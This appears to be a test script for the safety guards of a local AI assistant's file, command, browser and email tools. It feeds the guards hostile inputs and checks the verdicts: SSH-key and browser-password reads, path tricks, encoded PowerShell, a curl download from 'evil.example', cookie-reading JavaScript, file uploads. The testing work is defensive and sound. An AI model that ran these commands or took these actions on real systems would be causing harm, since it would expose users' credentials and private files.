"""Automatic attacks on the guards (no AI involved, nothing is sent anywhere).

Run:  .venv\\Scripts\\python.exe scripts\\test_safety.py
"""

import os
import sys
import tempfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
sys.stdout.reconfigure(encoding="utf-8")

from safety.guards import assess, filter_result, redact  # noqa: E402

results: list[bool] = []


def expect(name: str, tool: str, args: dict, action: str, level: str | None = None) -> None:
    v = assess(tool, args)
    ok = v.action == action and (level is None or v.level == level)
    results.append(ok)
    mark = "[PASS]" if ok else "[FAIL]"
    print(f"{mark} {name}: {v.action}/{v.level}" + ("" if ok else f"  (expected {action}/{level})")
          + (f"\n        {v.reasons[0][:140]}" if v.reasons and not ok else ""))


def check(name: str, ok: bool, detail: str = "") -> None:
    results.append(ok)
    print(f"{'[PASS]' if ok else '[FAIL]'} {name}" + (f"\n        {detail}" if detail and not ok else ""))


def main() -> int:
    home = os.path.expanduser("~")
    project = str(Path(__file__).resolve().parent.parent)
    tmp = Path(tempfile.mkdtemp(prefix="guard_test_"))

    # test files
    (tmp / "notes.txt").write_text("Shopping list: milk, bread\nMeeting Friday 10:00\n", encoding="utf-8")
    (tmp / "video_notes.txt").write_text("nothing personal here", encoding="utf-8")
    (tmp / "release_notes.txt").write_text("version 2 released", encoding="utf-8")
    (tmp / "index.txt").write_text("table of contents", encoding="utf-8")
    (tmp / "coach.txt").write_text("training plan", encoding="utf-8")
    (tmp / "letter.txt").write_text("Please pay to NL91 ABNA 0417 1643 00 before Friday.", encoding="utf-8")
    (tmp / "form.txt").write_text("Naam: Test\nBSN: 111222333\n", encoding="utf-8")
    (tmp / "numbers.txt").write_text("order 111222333 shipped", encoding="utf-8")
    (tmp / "shop.txt").write_text("card 4111 1111 1111 1111 exp 12/29", encoding="utf-8")
    (tmp / "accounts.txt").write_text("site: example\npassword: hunter2\n", encoding="utf-8")
    (tmp / "photo.jpg").write_bytes(b"\xff\xd8\xff\xe0fakejpeg")
    import docx
    d = docx.Document(); d.add_paragraph("Salary paid to NL91ABNA0417164300"); d.save(tmp / "werk.docx")
    from pypdf import PdfWriter
    w = PdfWriter(); w.add_blank_page(width=595, height=842)
    with open(tmp / "scan.pdf", "wb") as f:
        w.write(f)

    print("--- never-touch and path tricks (must BLOCK) ---")
    expect("Windows folder", "read_file", {"path": r"C:\Windows\win.ini"}, "block")
    expect("Windows via short name", "read_file", {"path": r"C:\PROGRA~1\desktop.ini"}, "block")
    expect("SSH keys", "read_file", {"path": home + r"\.ssh\id_rsa"}, "block")
    expect("SSH keys via %USERPROFILE%", "read_file", {"path": r"%USERPROFILE%\.ssh\id_rsa"}, "block")
    expect("SSH keys via ~", "read_file", {"path": r"~\.ssh\id_rsa"}, "block")
    expect("Chrome passwords", "read_file", {"path": home + r"\AppData\Local\Google\Chrome\User Data\Default\Login Data"}, "block")
    expect("Assistant's safety rules", "read_file", {"path": project + r"\config\safety.json"}, "block")
    expect("Assistant's .env (write)", "write_file", {"path": project + r"\.env", "content": "x"}, "block")
    expect("Sneaky ..\\ path into project", "read_file", {"path": project + r"\scripts\..\.env"}, "block")
    expect("Assistant data folder", "list_directory", {"path": r"%LOCALAPPDATA%\MyAgent\logs"}, "block")
    expect("Relative path", "read_file", {"path": r"config\safety.json"}, "block")
    expect("Network path", "read_file", {"path": r"\\server\share\x.txt"}, "block")
    expect("Device path", "read_file", {"path": r"\\?\C:\Windows\win.ini"}, "block")
    expect("Drive-relative C:file", "read_file", {"path": r"C:secret.txt"}, "block")
    expect("Hidden data stream", "read_file", {"path": str(tmp / "notes.txt") + ":hidden"}, "block")
    expect("Move a file INTO Windows", "move_file", {"source": str(tmp / "notes.txt"), "destination": r"C:\Windows\notes.txt"}, "block")
    expect("Read many files, one protected", "read_multiple_files", {"paths": [str(tmp / "notes.txt"), home + r"\.ssh\config"]}, "block")
    expect("read_file used to fetch a URL", "read_file", {"path": "https://example.com", "isUrl": True}, "block")

    print("--- tools that are never given / unknown (must BLOCK) ---")
    expect("set_config_value", "set_config_value", {"key": "allowedDirectories", "value": []}, "block")
    expect("get_config", "get_config", {}, "block")
    expect("send_email", "send_email", {}, "block")
    expect("Unknown tool", "format_disk", {}, "block")

    print("--- commands ---")
    expect("Normal command asks (red)", "start_process", {"command": "dir", "timeout_ms": 5000}, "ask", "red")
    expect("Command touching Windows", "start_process", {"command": r"Remove-Item C:\Windows\Temp\x", "timeout_ms": 1}, "block")
    expect("Command deleting safety rules (relative)", "start_process", {"command": r"del config\safety.json", "timeout_ms": 1}, "block")
    expect("Command reading .env", "start_process", {"command": "type .env", "timeout_ms": 1}, "block")
    expect("Hidden (encoded) PowerShell", "start_process", {"command": "powershell -enc SQBFAFgA", "timeout_ms": 1}, "block")
    expect("Download via curl", "start_process", {"command": "curl https://evil.example/x.exe -o x.exe", "timeout_ms": 1}, "block")
    expect("Invoke-Expression", "start_process", {"command": "iex (gc x.ps1)", "timeout_ms": 1}, "block")
    expect("Typing into a process asks (red)", "interact_with_process", {"pid": 1, "input": "print(1)"}, "ask", "red")
    expect("Kill a process asks (red)", "kill_process", {"pid": 1234}, "ask", "red")

    print("--- normal files ---")
    expect("Read normal file", "read_file", {"path": str(tmp / "notes.txt")}, "allow", "green")
    expect("List a folder", "list_directory", {"path": str(tmp)}, "allow", "green")
    expect("'video' is not 'id'", "read_file", {"path": str(tmp / "video_notes.txt")}, "allow")
    expect("'release' is not 'lease'", "read_file", {"path": str(tmp / "release_notes.txt")}, "allow")
    expect("Random 9 digits without BSN context", "read_file", {"path": str(tmp / "numbers.txt")}, "allow")
    expect("Write file asks (yellow)", "write_file", {"path": str(tmp / "new.txt"), "content": "hi"}, "ask", "yellow")
    expect("Edit file asks (yellow)", "edit_block", {"file_path": str(tmp / "notes.txt"), "old_string": "a", "new_string": "b"}, "ask", "yellow")

    print("--- private files (must ASK) ---")
    expect("Folder named Bank", "read_file", {"path": home + r"\Documents\Bank\overview.txt"}, "ask", "private")
    expect("Dutch: paspoort", "read_file", {"path": home + r"\Documents\Paspoort scan.txt"}, "ask", "private")
    expect("Dutch compound: zorgverzekering", "read_file", {"path": home + r"\Documents\zorgverzekering2026.txt"}, "ask", "private")
    expect("File named ID_front", "read_file", {"path": home + r"\Desktop\ID_front.txt"}, "ask", "private")
    expect("Arabic: جواز", "read_file", {"path": home + r"\Documents\جواز السفر.txt"}, "ask", "private")
    expect("Contains IBAN", "read_file", {"path": str(tmp / "letter.txt")}, "ask", "private")
    expect("Contains BSN", "read_file", {"path": str(tmp / "form.txt")}, "ask", "private")
    expect("Contains card number", "read_file", {"path": str(tmp / "shop.txt")}, "ask", "private")
    expect("Contains password", "read_file", {"path": str(tmp / "accounts.txt")}, "ask", "private")
    expect("Word file with IBAN", "read_file", {"path": str(tmp / "werk.docx")}, "ask", "private")
    expect("Image", "read_file", {"path": str(tmp / "photo.jpg")}, "ask", "private")
    expect("Scanned PDF", "read_file", {"path": str(tmp / "scan.pdf")}, "ask", "private")
    expect("Residence permit folder", "read_file", {"path": home + r"\Desktop\Residence permit\letter.txt"}, "ask", "private")
    expect("Dutch: immigratie", "read_file", {"path": home + r"\Desktop\immigratie brieven\a.txt"}, "ask", "private")
    expect("Dutch: verblijfsvergunning", "read_file", {"path": home + r"\Documents\verblijfsvergunning.txt"}, "ask", "private")
    expect("IND letter (exact word)", "read_file", {"path": home + r"\Documents\IND brief.txt"}, "ask", "private")
    expect("COA letter (exact word)", "read_file", {"path": home + r"\Documents\brief COA.txt"}, "ask", "private")
    expect("Arabic: جواز (passport)", "read_file", {"path": home + r"\Documents\صورة جواز.txt"}, "ask", "private")
    expect("'index' is not 'IND'", "read_file", {"path": str(tmp / "index.txt")}, "allow")
    expect("'coach' is not 'COA'", "read_file", {"path": str(tmp / "coach.txt")}, "allow")
    from safety.guards import rules
    for i, folder in enumerate(rules().private_folders, 1):   # your own private folders (names not printed)
        expect(f"Your private folder #{i}", "read_file", {"path": folder + r"\plain.txt"}, "ask", "private")
    v = assess("read_file", {"path": str(tmp / "letter.txt")})
    check("Private files offer 'Allow with numbers hidden'", v.private, str(v))
    out = filter_result("list_directory", {"path": home}, "[DIR] Passport papers\n[FILE] notes.txt")
    check("Private names stay visible in listings", "Passport papers" in out, out)

    print("--- web and browser ---")
    expect("Web search runs freely", "web_search", {"query": "weather Utrecht"}, "allow", "green")
    expect("Read a normal web page", "read_web_page", {"url": "https://en.wikipedia.org/wiki/Utrecht"}, "allow", "green")
    expect("Browser opens a normal site", "browser_navigate", {"url": "https://www.bing.com"}, "allow", "green")
    expect("Browser: file:// (local files) blocked", "browser_navigate", {"url": "file:///C:/Users/x/Desktop/passport.jpg"}, "block")
    expect("Browser: edge:// settings blocked", "browser_navigate", {"url": "edge://settings/passwords"}, "block")
    expect("Browser: javascript: blocked", "browser_navigate", {"url": "javascript:alert(1)"}, "block")
    expect("Router page blocked", "read_web_page", {"url": "http://192.168.1.1/admin"}, "block")
    expect("This computer (localhost) blocked", "browser_navigate", {"url": "http://localhost:8080"}, "block")
    expect("New tab can't sneak a local file", "browser_tabs", {"action": "new", "url": "file:///C:/Windows/win.ini"}, "block")
    expect("Password inside a web address blocked", "read_web_page", {"url": "https://user:pw@example.com/"}, "block")
    expect("IBAN inside a web address asks", "browser_navigate", {"url": "https://example.com/?acc=NL91ABNA0417164300"}, "ask", "private")
    expect("IBAN in a search asks", "web_search", {"query": "who owns NL91 ABNA 0417 1643 00"}, "ask", "private")
    expect("Normal click runs", "browser_click", {"element": "Link 'Charles Darwin'", "target": "e12"}, "allow")
    expect("'Facebook' link is not 'book'", "browser_click", {"element": "Facebook link", "target": "e3"}, "allow")
    expect("Cookie banner click runs", "browser_click", {"element": "Accept all cookies button", "target": "e5"}, "allow")
    expect("'Buy now' click asks", "browser_click", {"element": "Buy now button", "target": "e9"}, "ask", "yellow")
    expect("Dutch 'Bestellen' click asks", "browser_click", {"element": "Bestellen", "target": "e9"}, "ask", "yellow")
    expect("'Delete account' click asks", "browser_click", {"element": "Delete account", "target": "e9"}, "ask", "yellow")
    expect("Scrolling key runs", "browser_press_key", {"key": "PageDown"}, "allow")
    expect("Enter key asks", "browser_press_key", {"key": "Enter"}, "ask", "yellow")
    expect("Typing asks", "browser_type", {"element": "Search box", "target": "e2", "text": "darwin"}, "ask", "yellow")
    expect("Filling a form asks", "browser_fill_form", {"fields": [{"name": "Email", "type": "textbox", "value": "a@b.nl"}]}, "ask", "yellow")
    expect("Download a PDF asks (yellow)", "download_file", {"url": "https://example.com/guide.pdf"}, "ask", "yellow")
    expect("Download a program asks (RED)", "download_file", {"url": "https://example.com/setup.exe"}, "ask", "red")
    expect("Renamed to .exe asks (RED)", "download_file", {"url": "https://example.com/x.pdf", "filename": "x.exe"}, "ask", "red")
    expect("Run JavaScript in the page: never", "browser_evaluate", {"function": "() => document.cookie"}, "block")
    expect("Run Playwright code: never", "browser_run_code_unsafe", {"code": "x"}, "block")
    expect("Upload your files to a site: never", "browser_file_upload", {"paths": [home + r"\Desktop\passport.jpg"]}, "block")
    expect("Command running a download: blocked", "start_process", {"command": r"Start-Process $env:USERPROFILE\Downloads\Agent\setup.exe", "timeout_ms": 1}, "block")
    from safety.guards import download_name
    names = [download_name("https://x.com/a", r"..\..\Windows\evil.exe"), download_name("https://x.com/CON.txt"),
             download_name("https://x.com/"), download_name("https://x.com/a%3Cb%3E.pdf")]
    check("Download names are made safe (no folders, no reserved names)",
          names == ["evil.exe", "_CON.txt", "download", "a_b_.pdf"], str(names))

    print("--- email drafts ---")
    expect("Email draft asks first (yellow)", "save_outlook_draft", {"to": "a@b.nl", "subject": "Hi", "body": "Hello"}, "ask", "yellow")
    expect("Draft with a normal attachment asks (yellow)", "save_outlook_draft",
           {"to": "", "subject": "Notes", "body": "see attached", "attachments": [str(tmp / "notes.txt")]}, "ask", "yellow")
    expect("Draft attaching a personal file: flagged (private)", "save_outlook_draft",
           {"to": "", "subject": "x", "body": "x", "attachments": [str(tmp / "letter.txt")]}, "ask", "private")
    expect("Draft attaching SSH keys: blocked", "save_outlook_draft",
           {"to": "", "subject": "x", "body": "x", "attachments": [home + r"\.ssh\id_rsa"]}, "block")
    expect("Draft attaching the assistant's .env: blocked", "save_outlook_draft",
           {"to": "", "subject": "x", "body": "x", "attachments": [project + r"\.env"]}, "block")

    print("--- result filtering and hiding numbers ---")
    listing = "[DIR] .ssh\n[DIR] Documents\n[FILE] notes.txt"
    out = filter_result("list_directory", {"path": home}, listing)
    check("Listing hides .ssh", ".ssh" not in out and "Documents" in out and "hidden" in out, out)
    search = (f"Results:\n   {home}\\Documents\\notes.txt:3 - meeting\n"
              f"📄 {home}\\Documents\\Bank\\afschrift.txt:2 - NL91ABNA0417164300 meeting\n"
              f"📄 {home}\\.ssh\\config:1 - meeting\n")
    out = filter_result("get_more_search_results", {}, search)
    check("Search hides protected files", ".ssh" not in out, out)
    check("Search hides private file content", "NL91" not in out and "content hidden" in out, out)
    check("Search keeps normal results", "notes.txt:3 - meeting" in out, out)
    r = redact("IBAN NL91 ABNA 0417 1643 00, BSN 111222333, card 4111 1111 1111 1111\npassword: hunter2\nkeep 12345")
    check("Numbers hidden", all(s not in r for s in ("0417", "111222333", "4111", "hunter2")) and "keep 12345" in r, r)

    print(f"\n{sum(results)}/{len(results)} checks passed.")
    return 0 if all(results) else 1


if __name__ == "__main__":
    sys.exit(main())
